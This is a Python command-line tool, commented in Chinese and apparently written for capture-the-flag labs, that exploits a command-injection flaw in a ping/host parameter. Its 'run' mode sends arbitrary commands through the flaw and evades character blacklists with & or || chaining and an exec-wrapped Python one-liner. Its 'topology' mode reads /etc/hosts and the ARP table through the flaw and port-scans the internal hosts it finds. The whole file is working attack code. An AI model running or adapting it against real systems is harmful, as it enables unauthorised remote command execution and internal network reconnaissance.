#!/usr/bin/env python3
"""cmdrelay —— 命令注入点中继器(黑名单安全传输 + 拓扑侦察)。

定位:实战教训工具化。拿到一个「ping/host 参数注入」点后,手工要反复处理:
引号地狱、黑名单字符(;、&&、换行)、输出在 <pre> 里、还要摸内网拓扑。
本工具统一封装:

  1. run 模式:把命令拼到 ping 消音前缀后经注入点执行,抓 <pre> 输出。
     请求用 requests 构造(无 shell 引号问题);命令含黑名单字符时自行绕:
     - 多命令:用单 & 或 ||(若 ;/&& 被拦)
     - 换行:用 python3 -c "exec('...\\n...')" 形态(见 --py)
  2. topology 模式:在注入点上读 /etc/hosts + /proc/net/arp,对存活内网 IP
     做端口速扫——**同一生成器的不同实例,内网 IP 会互换,拓扑必须重新验证**。

用法:
  cmdrelay.py run --url http://h/proxy.php?url=http://inner/tools.php \\
      --cookie 'PHPSESSID=x' --cmd 'cat /challenge/flag1.txt'
  cmdrelay.py topology --url ... --cookie 'PHPSESSID=x' [--ports 21,22,80,8080]
  cmdrelay.py run ... --py 'import os'   # 自动包装成 exec("\\n") 形态
"""
from __future__ import annotations

import argparse
import html
import re
import sys

import requests

SINK = "-c1 -W1 127.0.0.1 >/dev/null 2>&1 & "


def relay(args, cmd: str) -> str:
    payload = (args.prefix or SINK) + cmd
    data = {}
    for kv in args.extra.split(","):
        if kv:
            k, _, v = kv.partition("=")
            data[k] = v
    data[args.field] = payload
    cookies = {}
    for c in args.cookie or []:
        k, _, v = c.partition("=")
        cookies[k] = v
    r = requests.post(args.url, data=data, cookies=cookies,
                      timeout=args.timeout, verify=False)
    m = re.search(r"<pre[^>]*>(.*?)</pre>", r.text, re.S)
    if m:
        return html.unescape(m.group(1)).strip()
    # 无 pre 时退回全页面(去标签)
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", r.text))[:2000]


def py_wrap(code: str) -> str:
    """把多行 python 包成单行 exec 形态,绕开换行/分号黑名单。"""
    esc = code.replace("\\", "\\\\").replace('"', '\\"').replace("\n", "\\n")
    return f'python3 -c "exec(\\"{esc}\\")"'


def topology(args) -> str:
    hosts = relay(args, "cat /etc/hosts")
    arp = relay(args, "cat /proc/net/arp")
    ips = sorted(set(re.findall(r"\b(?:172\.\d+|10\.\d+|192\.168\.\d+)\.\d+\b",
                                hosts + arp)))
    ports = [int(p) for p in args.ports.split(",") if p.strip()]
    scan_code = (
        "import socket\n"
        f"for h in {ips!r}:\n"
        f" for p in {ports!r}:\n"
        "  s=socket.socket()\n"
        "  s.settimeout(0.8)\n"
        "  r=s.connect_ex((h,p))\n"
        "  print(h,p,'OPEN' if r==0 else '-')\n"
        "  s.close()\n"
    )
    out = [f"[/etc/hosts + arp] 存活/声明 IP: {ips}", hosts.strip()[:400],
           "[端口扫描]"]
    out.append(relay(args, py_wrap(scan_code)))
    return "\n".join(out)


def main() -> int:
    ap = argparse.ArgumentParser(description="命令注入中继器")
    sub = ap.add_subparsers(dest="mode", required=True)
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--url", required=True, help="注入点完整 URL(POST)")
    common.add_argument("--field", default="host", help="注入参数名")
    common.add_argument("--cookie", action="append", help="Cookie k=v,可重复")
    common.add_argument("--extra", default="", help="其余参数 k=v,k=v")
    common.add_argument("--prefix", default=None,
                        help="消音前缀(默认 ping sink: -c1 -W1 … &)")
    common.add_argument("--timeout", type=float, default=60)
    r = sub.add_parser("run", parents=[common])
    r.add_argument("--cmd", help="要执行的命令")
    r.add_argument("--py", help="多行 python 代码,自动 exec 包装")
    t = sub.add_parser("topology", parents=[common])
    t.add_argument("--ports", default="21,22,80,443,8080,3306,8888,9000")
    args = ap.parse_args()

    if args.mode == "run":
        cmd = args.py and py_wrap(args.py) or args.cmd
        if not cmd:
            ap.error("需要 --cmd 或 --py")
        print(relay(args, cmd))
    else:
        print(topology(args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
